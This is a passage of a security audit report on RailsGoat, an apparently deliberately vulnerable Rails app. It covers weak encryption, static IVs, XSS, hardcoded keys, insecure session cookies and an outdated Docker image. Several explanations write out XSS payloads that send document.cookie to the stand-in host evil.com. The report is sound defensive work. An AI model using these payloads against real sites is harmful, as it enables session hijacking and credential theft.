- **Explanation**: `aes-256-cbc` is used with no integrity protection — no HMAC (encrypt-then-MAC) and no AEAD mode such as AES-GCM. CBC ciphertext is malleable: an attacker who can write to `encrypted_ssn` (e.g., through SQL injection or a mass-assignment/write endpoint) can flip bits in the IV/ciphertext to change the decrypted SSN plaintext in controlled ways. Additionally, because decryption failures (padding errors from `aes.final`) can be distinguished from successes wherever `decrypt_ssn`/`last_four` results are surfaced, a padding-oracle-style attack can progressively recover plaintext. Use an authenticated mode (AES-GCM) or encrypt-then-MAC.

### [LOW] Static IV reused for every encryption (CWE-329)
- **File**: `app/models/work_info.rb:16`
- **CWE**: CWE-329
- **Evidence**:
```
  16      aes.iv = iv if iv != nil
  ...
  34    def iv
  35      raise "No IV for this User" unless self.key_management.try(:iv).present?
  36      self.key_management.iv
  37    end
```
- **Explanation**: The IV is a fixed per-user value stored in `key_management` and reused for every encryption performed with the same global key; it is never freshly generated or rotated. Reusing a key/IV pair across messages in CBC mode yields deterministic ciphertext, leaking whether two encrypted values (or their prefixes) are identical, which violates CBC's requirement for a fresh random IV per message and weakens confidentiality of the stored SSNs.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled `first_name`
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `html_safe` marks the string as trusted and bypasses Rails' automatic HTML/JavaScript escaping in ERB templates. `first_name` is user-supplied data (set at registration or via account/profile updates). An attacker can register or update an account with a payload such as `<img src=x onerror=fetch('//evil.com/?c='+document.cookie)>` as their first name. Because this header is rendered in the shared layout on every authenticated page, the payload executes in the browser of any user/session that views a page containing this user's name (e.g., an admin reviewing the account), allowing session cookie theft, credential harvesting via injected login forms, or privileged actions performed in the victim's session. The developer comment immediately above (lines 41–46) even acknowledges the unsafe pattern. The fix is to remove `html_safe` and let `<%= %>` escape the value.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via `document.write` of URL hash parameter
- **File**: `app/views/sessions/new.html.erb:84-89`
- **CWE**: CWE-79
- **Evidence**:
```
    var hashParam = location.hash.split("#")[1];
    if (hashParam) {
      var paramName = hashParam.split('=')[0];
      var paramValue = decodeURIComponent(hashParam.split('=')[1]);
      // VULNERABLE: Directly writing user input to DOM
      document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
```
- **Explanation**: The script reads `location.hash`, URL-decodes the value after `=`, and concatenates it into a string passed to `document.write()`, which parses it as HTML. An attacker can send a victim a link such as `https://<host>/sessions/new#lang=%3Cimg%20src=x%20onerror=fetch('//evil.com/?c='%2Bdocument.cookie)%3E`; when the page loads, the decoded payload is written into the DOM and the injected handler executes in the application's origin. Because this is the login page, the injected script runs alongside the credential form and can keylog or exfiltrate the email/password the victim submits, steal session cookies, or rewrite the page for phishing. Since the payload lives in the URL fragment, it is never sent to the server, so it bypasses server-side input filtering and leaves no trace in server logs; the `decodeURIComponent` call also lets attackers smuggle fully-encoded payloads past naive fragment-based filters.

## config/initializers/constants.rb

### [HIGH] Hardcoded access token salt in source code
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The salt used to derive access tokens is hardcoded and committed to the repository. Anyone with read access to the codebase (insiders, leaked/exposed repository, CI artifacts, published gems) learns this static value, making all derived tokens deterministic. An attacker can then perform offline brute-force/rainbow-table attacks against token values, or forge valid access tokens if the token scheme is derivable from user data plus this salt. Cryptographic secrets must be supplied at runtime (e.g., Rails credentials or environment variables) and never stored in source control; salts for token derivation should be unique per record.

### [HIGH] Hardcoded static initialization vector (IV)
- **File**: `config/initializers/constants.rb:3`
- **CWE**: CWE-329
- **Evidence**:
```
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A fixed IV is defined as a global constant, implying the same IV is reused for every encryption operation with the same key. IV reuse in modes like CBC or CTR causes identical plaintext prefixes to yield identical ciphertext and enables XOR-based plaintext recovery (the classic "two-time pad" problem), letting an attacker who captures multiple ciphertexts perform pattern analysis and partial plaintext recovery. Any attacker with source access also immediately knows the IV. Additionally, the constant is 27 characters, which does not match a standard 16-byte AES block, suggesting it may be truncated or padded ad hoc. IVs must be generated with a cryptographically secure random generator for each encryption and stored alongside the ciphertext.

## config/initializers/key.rb

### [MEDIUM] Hardcoded cryptographic key committed to source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-321
- **Evidence**:
```ruby
if Rails.env.production?
  # Specify env variable/location/etc. to retrieve key from
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: A cryptographic key is hardcoded directly in the codebase and committed to version control. Anyone with read access to the repository — and, since this value originates from a publicly available codebase, effectively anyone on the internet — knows the key. The value itself is a trivially predictable sequential pattern ("123456789101112" repeated) with no entropy, so it also falls to trivial guessing if the algorithm is known. Any data encrypted, signed, or otherwise protected with `KEY` in development/test/staging environments can be decrypted or forged by an attacker, and staging environments commonly hold production-derived data. Furthermore, because Rails falls back to `development` when `RAILS_ENV`/`RACK_ENV` are unset, a deployment that fails to set the environment variable silently executes this branch and runs an internet-facing application with this publicly known key. The key must be supplied via Rails encrypted credentials or environment variables in every environment and never stored in source.

### [LOW] No key material configured for production environment
- **File**: `config/initializers/key.rb:13`
- **CWE**: CWE-1188
- **Evidence**:
```ruby
if Rails.env.production?
  # Specify env variable/location/etc. to retrieve key from
else
```
- **Explanation**: The production branch of this key-management initializer is empty — key retrieval is left as a TODO comment. In a genuine production deployment the `KEY` constant is never defined, so any cryptographic operation referencing it raises `NameError`, and there is no mechanism enforcing that a key is actually provisioned. This makes broken or silently skipped crypto in production the default state, and it strongly pressures operators into insecure "fixes" such as hardcoding a key elsewhere. Compounding this, the only defined behavior is the `else` branch: any deployment where `RAILS_ENV` is unset or misspelled falls back to the hardcoded, publicly known key instead of failing closed. Key provisioning should be mandatory for all environments, with startup failing loudly if no key is available.

## config/initializers/session_store.rb

### [HIGH] Session cookie explicitly served without HttpOnly flag
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The `httponly: false` option explicitly disables the HttpOnly flag on the `_railsgoat_session` cookie, which stores the user's Rails session identifier. This makes the cookie readable from JavaScript via `document.cookie`. Any XSS vulnerability elsewhere in the application (even a minor one) allows an attacker to run `new Image().src="http://evil.com/?c="+document.cookie`, exfiltrate the session cookie, and hijack the victim's authenticated session, resulting in full account takeover. The HttpOnly flag exists specifically to prevent this attack path; disabling it on the session cookie is an insecure configuration.

### [LOW] Session cookie not restricted to HTTPS (missing Secure flag)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-614
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session store configuration does not set `secure: true`, so the `_railsgoat_session` cookie lacks the Secure attribute and will be transmitted over plaintext HTTP connections. A network-level attacker (e.g., MITM on public Wi-Fi) can passively capture the session cookie when a victim makes any HTTP request to the application and reuse it to impersonate the user. Adding `secure: true` (and `same_site: :lax`) restricts the cookie to encrypted transport.

## openshift-configs/Dockerfile

### [MEDIUM] Outdated, end-of-life Ruby base image with known CVEs
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: The image pins Ruby 2.6.5 (released Nov 2019). The Ruby 2.6 series reached end of life in April 2022, so this runtime no longer receives security patches and is affected by multiple publicly known vulnerabilities fixed in later 2.6.x patch releases (e.g., CVE-2021-41817 ReDoS in date parsing, CVE-2022-28739 buffer over-read in `String#to_*` conversions, CVE-2020-8130). Additionally, the `ruby:2.6.5` image is based on Debian Buster, which is also EOL, so the `apt-get install nodejs build-essential libpq-dev` packages pulled at line 2 come from an unpatched archive. An attacker can exploit these known, unpatched bugs (DoS via ReDoS, memory disclosure/crash via the buffer over-read) against the running application. Fix: rebuild on a currently supported base (e.g., `ruby:3.2-slim` or a maintained 2.7+ image if pinned for compatibility) and re-run `bundle install`.

### [LOW] Container runs as root — no USER directive
- **File**: `openshift-configs/Dockerfile:10`
- **CWE**: CWE-250
- **Evidence**:
```
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The Dockerfile never declares a `USER`, so the image's default user is `root` (UID 0). While OpenShift's restricted SCC will override this with a random non-root UID at runtime, the same image run with plain `docker run`, Kubernetes without PodSecurity enforcement, or CI pipelines will execute the application as root inside the container. A compromised application process then runs with full root privileges in the container, making container escape, tampering with the image filesystem, and attacking other containers on the host substantially easier (CIS Docker Benchmark 4.1 violation). Fix: append `USER 1001` (or an appropriate non-root UID) after the `chgrp`/`chmod` step — the group-0 ownership already applied makes the image compatible with OpenShift's arbitrary-UID requirement.
